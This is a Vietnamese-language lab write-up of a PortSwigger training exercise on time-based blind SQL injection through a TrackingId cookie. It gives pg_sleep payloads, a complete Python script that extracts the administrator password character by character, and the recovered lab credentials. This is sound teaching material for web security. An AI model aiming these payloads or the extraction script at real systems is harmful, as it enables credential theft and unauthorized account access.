# Lab 15: Blind SQL injection with time delays and information retrieval

## Mô tả lab

Lab này chứa một lỗ hổng SQL Injection dạng **blind** (không trả dữ liệu trực tiếp). Ứng dụng sử dụng cookie **TrackingId** cho mục phân tích và thực thi một truy vấn SQL chứa giá trị cookie đó. Kết quả truy vấn không được trả về trong nội dung trang, và ứng dụng không đổi phản hồi khi truy vấn trả về rows hoặc gây lỗi. Tuy nhiên truy vấn được thực thi đồng bộ (synchronous), do đó ta có thể ép server thực hiện các thời gian chờ có điều kiện (time delays) để suy luận thông tin.

**Mục tiêu:** tìm **mật khẩu của user `administrator`** và đăng nhập vào tài khoản này.

---

## 1. Xác nhận lỗ hổng

1. Truy cập trang front page của lab, bật Burp Proxy và chặn request.

   ![Screenshot 1](./images/Picture1.png)

2. Tìm header `Cookie` có `TrackingId` (ví dụ `TrackingId=xyz; session=...`).

   ![Screenshot 2](./images/Picture2.png)

3. Gửi request sang **Repeater** để thử nghiệm.

4. Payload kiểm thử delay (URL-encoded). Kiểm tra điều kiện TRUE (sẽ có delay ~10 giây):

```
TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```

   ![Screenshot 3](./images/Picture3.png)

5. Kiểm tra điều kiện FALSE (không có delay):

```
TrackingId=x'%3BSELECT+CASE+WHEN+(1=2)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```



Kết luận: tồn tại **time-based blind SQLi** trên cookie `TrackingId`.

---

## 2. Kiểm tra sự tồn tại của user `administrator`

Thực hiện payload:

```
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![Screenshot 5](./images/Picture5.png)

Kết quả: thời gian phản hồi có delay (~11 giây) → có user `administrator`.

---

## 3. Xác định độ dài mật khẩu admin

Sử dụng điều kiện trên `LENGTH(password)` (PostgreSQL). Thử các giá trị `N`:

```
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator' AND LENGTH(password)>N)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

Thay `N = 1, 2, 3, ...` cho đến khi điều kiện chuyển từ TRUE → FALSE (FALSE có nghĩa ứng dụng phản hồi ngay lập tức, không delay).

Kết quả thử: độ dài mật khẩu là **20** ký tự.

---

## 4. Lấy từng ký tự mật khẩu (Burp Intruder)

Ý tưởng: dò từng ký tự bằng `SUBSTRING(password, i, 1) = 'c'` và đo thời gian phản hồi; ký tự nào gây delay là ký tự đúng. Trong Burp Intruder, đặt một payload position quanh ký tự thử và dùng danh sách payload `a-z0-9` (hoặc tập ký tự phù hợp).

**Template payload (ví dụ kiểm tra vị trí 7, ký tự 'a'):**

```
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator' AND SUBSTRING(password,7,1)='a')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

**Một vài ảnh minh họa thao tác Intruder / positions / payloads:**

![Screenshot 6](./images/Picture6.png)  
![Screenshot 7](./images/Picture7.png)  
![Screenshot 8](./images/Picture8.png)

> Ghi chú: Burp Community có giới hạn Intruder; nếu bị throttled bạn có thể dùng script tự động hoá bằng `requests`.

---

## 5. Script mẫu (Python) — time-based blind extraction (binary-search)

Dưới đây là script mẫu đã được dùng trong lab (đặt trong khối code để dễ copy). **Chú ý:** thay `url_frontpage` và `session_cookie` bằng giá trị của bạn khi chạy.

```python
#!/usr/bin/env python3
# sqli_time_blind.py
# Yêu cầu: pip install requests
# Dùng cho PortSwigger lab (time-based blind)

import requests, time, sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ========== CẤU HÌNH ==========
url_frontpage = "https://0a67001e042b212d824dd43e000c000d.web-security-academy.net/"
session_cookie = "TGdgixyWv4WzQv2eApY4kdtN4tSsgNJf"
SLEEP_TIME = 5            # pg_sleep(seconds)
PASSWORD_LENGTH = 20      # đã biết = 20
MAX_PASSWORD_LEN = 30
VERIFY_SSL = False
TIME_THRESHOLD = 4        # nếu response time > 4s coi là delay
# ==============================

headers = {"User-Agent": "Mozilla/5.0 (compatible)"}
sess = requests.Session()
sess.headers.update(headers)
base_cookies = {"session": session_cookie}

def build_tracking_payload(condition: str):
    raw = "x';SELECT CASE WHEN (" + condition + ") THEN pg_sleep(" + str(SLEEP_TIME) + ") ELSE pg_sleep(0) END FROM users--"
    return raw

def send_and_measure(payload_value):
    cookies = dict(base_cookies)
    cookies["TrackingId"] = payload_value
    t0 = time.time()
    try:
        r = sess.get(url_frontpage, cookies=cookies, verify=VERIFY_SSL, timeout=SLEEP_TIME + 10)
    except requests.exceptions.ReadTimeout:
        return SLEEP_TIME + 1.0
    except Exception as e:
        print("Request error:", e)
        return 0
    return time.time() - t0

def detect_length(max_len=MAX_PASSWORD_LEN):
    print("[*] Detecting password length up to", max_len)
    for n in range(0, max_len+1):
        cond = "username='administrator' AND LENGTH(password)>{}".format(n)
        payload = build_tracking_payload(cond)
        t = send_and_measure(payload)
        print("  test LENGTH> {} : {:.2f}s".format(n, t))
        if t > TIME_THRESHOLD:
            continue
        else:
            length = n
            print("[+] Determined length:", length)
            return length
    print("[-] Reached max without finding exact length")
    return None

def get_password_char_at(pos):
    # binary search ASCII range 48..122 (0-9 a-z etc)
    lo = 48
    hi = 122
    while lo <= hi:
        mid = (lo + hi) // 2
        cond = "username='administrator' AND ASCII(SUBSTRING(password,{pos},1))>{mid}".format(pos=pos, mid=mid)
        payload = build_tracking_payload(cond)
        t = send_and_measure(payload)
        if t > TIME_THRESHOLD:
            lo = mid + 1
        else:
            hi = mid - 1
    if 32 <= lo <= 126:
        return chr(lo)
    return None

def extract_password(length):
    pwd = ""
    for i in range(1, length+1):
        ch = get_password_char_at(i)
        if ch is None:
            print("[-] Could not determine char at pos", i)
            pwd += "?"
        else:
            pwd += ch
            print("[+] pos {:02d} -> {}".format(i, ch))
    return pwd

def main():
    if session_cookie == "PASTE_YOUR_SESSION_COOKIE_HERE" or "YOUR-LAB" in url_frontpage:
        print("Edit the script: set session_cookie and url_frontpage. Exiting.")
        sys.exit(1)
    length = PASSWORD_LENGTH
    if length is None:
        length = detect_length(MAX_PASSWORD_LEN)
        if length is None:
            print("Could not determine length automatically. Try setting PASSWORD_LENGTH manually.")
            sys.exit(1)
    print("[*] Extracting password of length", length)
    password = extract_password(length)
    print("[*] Password:", password)

if __name__ == "__main__":
    main()
```

---

## Kết quả sau khi chạy

![Screenshot 9](./images/Picture9.png)

*(Ảnh minh họa kết quả chạy script / Intruder; payload nào có thời gian > ~10000 ms thì được ghi nhận là ký tự đúng.)*

**Password (kết quả cuối cùng):** `2mnefvsf9bim9rq5px4a`

---

## 6. Đăng nhập tài khoản admin

Sử dụng thông tin:

- **Username:** `administrator`  
- **Password:** `2mnefvsf9bim9rq5px4a`

Đăng nhập tại `My account` → `Login`.

![Screenshot 10](./images/Picture10.png)  
![Screenshot 12](./images/Picture12.png)

---

